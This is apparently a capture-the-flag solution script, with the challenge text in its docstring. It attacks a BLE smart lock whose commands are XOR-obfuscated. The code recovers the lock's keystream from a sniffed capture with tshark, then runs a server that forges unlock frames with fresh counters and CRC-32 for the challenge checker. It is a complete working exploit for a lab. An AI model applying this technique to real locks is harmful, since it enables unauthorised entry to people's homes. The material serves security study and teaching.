"""
Smart lock

A BLE smart lock does not use Bluetooth pairing: its vendor "secures" the commands in the application. Your capture (BLE link-layer sniffer, in the attachments) shows the owner's app locking and unlocking the door several times. Open the door yourself.

What the vendor's documentation says
On every connection the app reads the command counter, then the lock notifies a 4-byte random challenge.
The app writes a command frame of 11 bytes: opcode, counter, challenge and a CRC-32, "encrypted" with a key unique to each lock.
The lock answers with a status frame in the same format: status 0x00 means success.
A frame whose challenge, counter or CRC is wrong is dropped: "replay attacks are impossible".
Work out the layout and the key from the capture.

Live part: the lock calls your app
The checker plays your capture's lock over a line-based "BLE over TCP" bridge. Listen on port 9101/tcp of your VPN address. On each connection the lock sends one line:

NOTIFY 0x<challenge handle> <challenge, 8 hex digits>
and expects one line from you:

WRITE 0x<command handle> <frame, 22 hex digits>
If the lock accepts the frame it sends NOTIFY 0x<status handle> <status frame> and closes the connection. The checker opens the door twice, on two connections with different challenges: your app must build each frame on the spot, with a counter greater than any the lock has already seen.

Useful Wireshark filters and fields: btatt, btatt.opcode, btatt.handle, btatt.value, btle.access_address.

"""
import socket, zlib, shutil, subprocess
from pathlib import Path

PCAP = Path(__file__).with_name("capture-7.pcap")

# (opcode, handle) -> ruolo del frame, dai btatt della cattura
ROLES = {("0x0b", "0x0038"): "counter",
         ("0x1b", "0x0030"): "challenge",
         ("0x12", "0x0033"): "command",
         ("0x1b", "0x0035"): "status"}


def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def find_tshark():
    t = shutil.which("tshark")
    if t:
        return t
    mac = "/Applications/Wireshark.app/Contents/MacOS/tshark"
    if Path(mac).is_file():
        return mac
    raise SystemExit("serve tshark: installa Wireshark")


def read_sessions():
    cmd = [find_tshark(), "-r", str(PCAP), "-Y", "btatt", "-T", "fields",
           "-e", "btle.access_address", "-e", "btatt.opcode",
           "-e", "btatt.handle", "-e", "btatt.value"]
    out = subprocess.check_output(cmd, text=True)
    sessions = {}
    for line in out.splitlines():
        addr, opcode, handle, value = line.split("\t")
        role = ROLES.get((opcode, handle))
        if role and value:
            sessions.setdefault(addr, {})[role] = bytes.fromhex(value.replace(":", ""))
    return [s for s in sessions.values() if len(s) == 4]  # solo connessioni complete


def recover_key(s):
    ctr = int.from_bytes(s["counter"], "little") + 1   # il comando usa (counter letto + 1)
    key = bytes([s["status"][0] ^ 0x00])               # status di successo = 0x00
    key += xor(s["command"][1:3], ctr.to_bytes(2, "little"))
    key += xor(s["command"][3:7], s["challenge"])
    header = xor(s["command"][:7], key)                # opcode|counter|challenge in chiaro
    key += xor(s["command"][7:], (zlib.crc32(header) & 0xFFFFFFFF).to_bytes(4, "little"))
    return key


# --- analisi della cattura: ricavo chiave e counter di partenza ---
sessions = read_sessions()
KS = recover_key(sessions[0])                          # keystream XOR della serratura
counter = max(int.from_bytes(xor(s["command"], KS)[1:3], "little") for s in sessions)
print("keystream:", KS.hex())
print("counter piu' alto visto:", counter)

# --- app finta: rispondo al checker in tempo reale ---
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", 9101))
srv.listen()
print("in ascolto su 9101...")

while True:
    conn, _ = srv.accept()
    f = conn.makefile("rwb")

    challenge = bytes.fromhex(f.readline().decode().split()[-1])  # NOTIFY ... <challenge>
    counter += 1
    head = bytes([0x01]) + counter.to_bytes(2, "little") + challenge   # op|ctr|challenge
    plain = head + (zlib.crc32(head) & 0xFFFFFFFF).to_bytes(4, "little")  # + CRC-32
    frame = xor(plain, KS)                                             # XOR keystream

    f.write(f"WRITE 0x0033 {frame.hex()}\n".encode())
    f.flush()
    print(f.readline().decode().strip())   # stampa lo status del lock
    conn.close()
